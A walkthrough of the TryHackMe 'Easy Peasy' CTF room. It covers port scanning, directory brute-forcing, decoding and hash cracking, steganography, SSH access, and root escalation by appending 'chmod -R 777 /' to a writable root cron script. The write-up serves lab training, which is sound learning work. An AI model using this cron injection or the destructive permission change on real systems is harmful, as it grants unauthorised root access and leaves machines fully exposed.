# [Easy Peasy CTF](https://tryhackme.com/room/easypeasyctf)

## Task 1

### Q: 'How many ports are open?'

We are directed to use Nmap, a network exploration / port scanner.

To scan a range of ports, we use the `-p` option. By omitting the start and end range values, `nmap` scans all ports from 1 to 65535.

We can also use `-T5`, the fastest timing template, to increase how fast `nmap` sends probes.

Finally, we can add the `--verbose` option to see discovered ports in the output of the command as they are discovered.

```
nmap -p- [target IP] -T5 --verbose
```

We (eventually) see output describing 3 open ports:

```
PORT      STATE    SERVICE
80/tcp    open     http
6498/tcp  open     unknown
65524/tcp open     unknown
```

### Q: 'What is the version of nginx?'

To answer this, we can use the `-sV` option with `nmap` to enable version detection on the 3 discovered open ports (though we would expect nginx to be running on port 80).

```
nmap [target IP] -p 80,6498,65524 -sV --verbose
```

```
PORT      STATE SERVICE VERSION
80/tcp    open  http    nginx 1.16.1
6498/tcp  open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
65524/tcp open  http    Apache httpd 2.4.43 ((Ubuntu))
```

Observe that nginx version 1.16.1 is running on port 80.

The command output also answers the next question.

### Q: 'What is running on the highest port?'

Observe that Apache is running on the highest port (65524).

## Task 2

### Q: 'Using GoBuster, find flag 1.'

We are directed to use Gobuster, a directory/file/DNS brute-forcing tool.

We can enumerate files/directories with `gobuster` in 'directory mode' (`dir`).

We need a wordlist. You can find lots in [this GitHub repository](https://github.com/gmelodie/awesome-wordlists), from which I will use wordlist from the `dirb` tool, `common.txt.`.

```
gobuster dir -u [target IP] -w ./common.txt
```

Output should reveal three directories/files:

```
hidden               (Status: 301) [Size: 169]
index.html           (Status: 200) [Size: 612]
robots.txt           (Status: 200) [Size: 43]
```

First, I inspect `robots.txt` in my browser, but find nothing interesting.

The next file to inspect is `index.html`. I view the page source, but it appears to be a regular nginx welcome message.

Next, I navigate to the `hidden` directory. The page is titled 'Welcome to ctf!', and the browser renders an image depicting a room. The image contains some uninteresting German text and the page source also contains nothing interesting.

Now, it makes sense to enumerate the `hidden` directory in the same way as before:

```
gobuster dir -u [target IP]/hidden -w ./common.txt
```

The output contains:

```
index.html           (Status: 200) [Size: 390]
whatever             (Status: 301) [Size: 169]
```

The file, `index.html`, is likely the page we have already seen.

Next, we can navigate to the directory `hidden/whatever`. Although the page is titled 'dead end', the page source reveals what looks to be a Base64 string.

Using [CyberChef](https://cyberchef.io/), we can easily decode the string from Base64, revealing the first flag.

### Q: 'Further enumerate the machine, what is flag 2?'

We can enumerate the directory `hidden/whatever`.

```
gobuster dir -u [target IP]/hidden/whatever -w ./common.txt
```

Output only reveals the file `index.html`, which we have already seen.

Recall that there is another http service, Apache, running on port 65524 for us to enumerate.

```
gobuster dir -u http://[target IP]:65524 -w ./common.txt
```

```
.hta                 (Status: 403) [Size: 282]
.htaccess            (Status: 403) [Size: 282]
.htpasswd            (Status: 403) [Size: 282]
index.html           (Status: 200) [Size: 10818]
robots.txt           (Status: 200) [Size: 153]
server-status        (Status: 403) [Size: 282]
```

The only pages with a 200 status code `index.html` and `robots.txt`. I inspect `robots.txt` in my browser first. This reveals a string that appears to be a hash, and some text to hint that this hash is indeed a flag.

To identify the type of hash, we can use a `hashid`. Then, we can use `hashcat` to crack the hash. By including the `-m` option, `hashid` will include the correspondig `hashcat` mode in output.

```
hashid a18672860d0510e5ab6699730763b250 -m
```

Output indicates it could be an MD5 digest, corresponding to `hashcat` mode 0.

Using `hashcat`, I would first try to crack the hash using `rockyou.txt`, the 'go-to' wordlist for passwords. We can use the simple 'wordlist' attack mode (`-a 0`). The hash must be in a file when using `hashcat`.

```
hashcat -a 0 -m 0 ./hash.txt ./rockyou.txt
```

However, this was not successful. This would be the case if the hash input was the flag itself. Therefore, it is unlikely to appear in the wordlist.

I made a simple Google search for a 'md5 hash cracking tool'. The first result was [this tool](https://hashes.com/en/decrypt/hash), which indeed cracked the hash, revealing the second flag.

### Q: 'Crack the hash with easypeasy.txt, What is the flag 3?'

Next, we can look at `index.html`, the only other page we can inspect.

It appears to be a regular Apache welcome page. However, a simple `ctrl`+`f` search for 'flag' in the page source reveals the third flag in plain text. There was no need to use the provided wordlist, `easypeasy.txt`, as the question hinted.

### Q: 'What is the hidden directory?'

Another `ctrl` + `f` for 'hidden' reveals an encoded string with the hint 'its encoded with ba....', implying some binary-to-text encoding scheme was used (e.g. Base64, Base32).

Back to [CyberChef](https://cyberchef.io/), we can try a few 'Base...' encoding schemes until we find one that 'works'. The Base62 reveals the encoded text to be `/n0th1ng3ls3m4tt3r`, likely to be a route we can browse to. Running `gobuster` in directory mode does not reveal any pages except `index.html`.

### Q: 'Using the wordlist that provided to you in this task crack the hash what is the password?'

When navigating to the index page, the browser displays a very 'hackery' looking page with lots of green numbers on a black background, as well as an image with uninteresting 20-digit binary numbers. However, the page source reveals what looks to be another hash.

Back to `hashid`:

```
hashid 940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81 -m
```

The output contained the following algorithms which had corresponding Hashcat modes:

```
[+] SHA-256 [Hashcat Mode: 1400]
[+] GOST R 34.11-94 [Hashcat Mode: 6900]
[+] SHA3-256 [Hashcat Mode: 5000]
```

I try to crack it using the provided word list, as hinted.

```
hashcat -a 0 -m 1400 ./hash2.txt ./easypeasy_1596838725703.txt
```

No cigar. Next, I try mode 6900:

```
hashcat -a 0 -m 6900 ./hash2.txt ./easypeasy_1596838725703.txt
```

```
Status...........: Cracked
```

Success! The result was a string that appears to be a password.

### Q: 'What is the password to login to the machine via SSH?'

Of course, my first attempt was to `ssh` into root, providing the password we just found when prompted... but this did not succeed.

I double checked that I did not miss anything on the Apache welcome page.

Next, I checked all the images. They are all sourced from Pixabay except one: `binarycodepixabay.jpg`.

I will use `steghide` with the `-sf <filename>` extracting option to extract data from a given file.

```
steghide extract -sf ./binarycodepixabay.jpg
```

I was prompted for a passphrase. I entered 'mypasswordforthatjob', and received the output:

```
wrote extracted data to 'secrettext.txt'.
```

The file contained the following:

```
username:boring
password:
01101001 01100011 01101111 01101110 01110110 01100101 01110010 01110100 01100101 01100100 01101101 01111001 01110000 01100001 01110011 01110011 01110111 01101111 01110010 01100100 01110100 01101111 01100010 01101001 01101110 01100001 01110010 01111001
```

I first tried to `ssh` into the `boring` user with this (very long) password, which failed. Next, I decoded the binary numbers using [CyberChef](https://cyberchef.io/), which gave me a string that very much looked like a password. I tried this password on my next `ssh` attempt:

```
You Have 1 Minute Before AC-130 Starts Firing
XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
!!!!!!!!!!!!!!!!!!I WARN YOU !!!!!!!!!!!!!!!!!!!!
You Have 1 Minute Before AC-130 Starts Firing
XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
!!!!!!!!!!!!!!!!!!I WARN YOU !!!!!!!!!!!!!!!!!!!!
boring@kral4-PC:~$
```

Success! Though, I was perplexed by the login message.

### Q: 'What is the user flag?'

Naturally, I started by using `ls` on the home directory:

```
boring@kral4-PC:~$ ls -al
total 40
drwxr-xr-x 5 boring boring 4096 Jun 15  2020 .
drwxr-xr-x 3 root   root   4096 Jun 14  2020 ..
-rw------- 1 boring boring    2 Jul 16 14:22 .bash_history
-rw-r--r-- 1 boring boring  220 Jun 14  2020 .bash_logout
-rw-r--r-- 1 boring boring 3130 Jun 15  2020 .bashrc
drwx------ 2 boring boring 4096 Jun 14  2020 .cache
drwx------ 3 boring boring 4096 Jun 14  2020 .gnupg
drwxrwxr-x 3 boring boring 4096 Jun 14  2020 .local
-rw-r--r-- 1 boring boring  807 Jun 14  2020 .profile
-rw-r--r-- 1 boring boring   83 Jun 14  2020 user.txt
```

I found a file, `user.txt`. Inspecting its contents...

```
boring@kral4-PC:~$ cat user.txt
User Flag But It Seems Wrong Like It`s Rotated Or Something
synt{a0jvgf33zfa0ez4y}
```

...reveals a string similar to a flag. The string appears to be 'rotated'.

Back to [CyberChef](https://cyberchef.io/), I looked for a tool to rotate the string. I tried ROT13 which revealed the user flag.

### Q: 'What is the root flag?'

As it is mentioned in the room description, we know we are going to escalate privileges using a vulnerable cronjob (cron is a common time-based scheduler):

```
boring@kral4-PC:~$ which cron
/usr/sbin/cron
```

Therefore, the next step was to check out `/etc/crontab`, a file used to manage tasks to be executed by the cron daemon:

```
boring@kral4-PC:/etc$ cat crontab
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user	command
17 *	* * *	root    cd / && run-parts --report /etc/cron.hourly
25 6	* * *	root	test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6	* * 7	root	test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6	1 * *	root	test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
#
* *    * * *   root    cd /var/www/ && sudo bash .mysecretcronjob.sh
```

The last line very much stuck out, so I navigated to `/var/www` to investigate:

```
boring@kral4-PC:~$ cd /var/www
boring@kral4-PC:/var/www$ ls -al
total 16
drwxr-xr-x  3 root   root   4096 Jun 15  2020 .
drwxr-xr-x 14 root   root   4096 Jun 13  2020 ..
drwxr-xr-x  4 root   root   4096 Jun 15  2020 html
-rwxr-xr-x  1 boring boring   33 Jun 14  2020 .mysecretcronjob.sh
```

We indeed have permission to write to this file. The file script currently contains:

```
#!/bin/bash
# i will run as root
```

I will append this line:

```
chmod -R 777 /
```

Now, I just have check periodically to see if the script was executed...

```
ls: cannot open directory '/root': Permission denied
boring@kral4-PC:/var/www$ ls /root
```

Success!

I assumed the root flag would appear in `/root`, considering the user flag was in `/home/boring`. So:

```
ls: cannot open directory '/root': Permission denied
boring@kral4-PC:/var/www$ ls /root
boring@kral4-PC:/var/www$ ls -al /root
total 40
drwxrwxrwx  5 root root 4096 Jun 15  2020 .
drwxrwxrwx 23 root root 4096 Jun 15  2020 ..
-rwxrwxrwx  1 root root  883 Jun 15  2020 .bash_history
-rwxrwxrwx  1 root root 3136 Jun 15  2020 .bashrc
drwxrwxrwx  2 root root 4096 Jun 13  2020 .cache
drwxrwxrwx  3 root root 4096 Jun 13  2020 .gnupg
drwxrwxrwx  3 root root 4096 Jun 13  2020 .local
-rwxrwxrwx  1 root root  148 Aug 17  2015 .profile
-rwxrwxrwx  1 root root   39 Jun 15  2020 .root.txt
-rwxrwxrwx  1 root root   66 Jun 14  2020 .selected_editor
boring@kral4-PC:/var/www$ cat /root/.root.txt
```

Inside `/root/.root.txt` was the root flag.
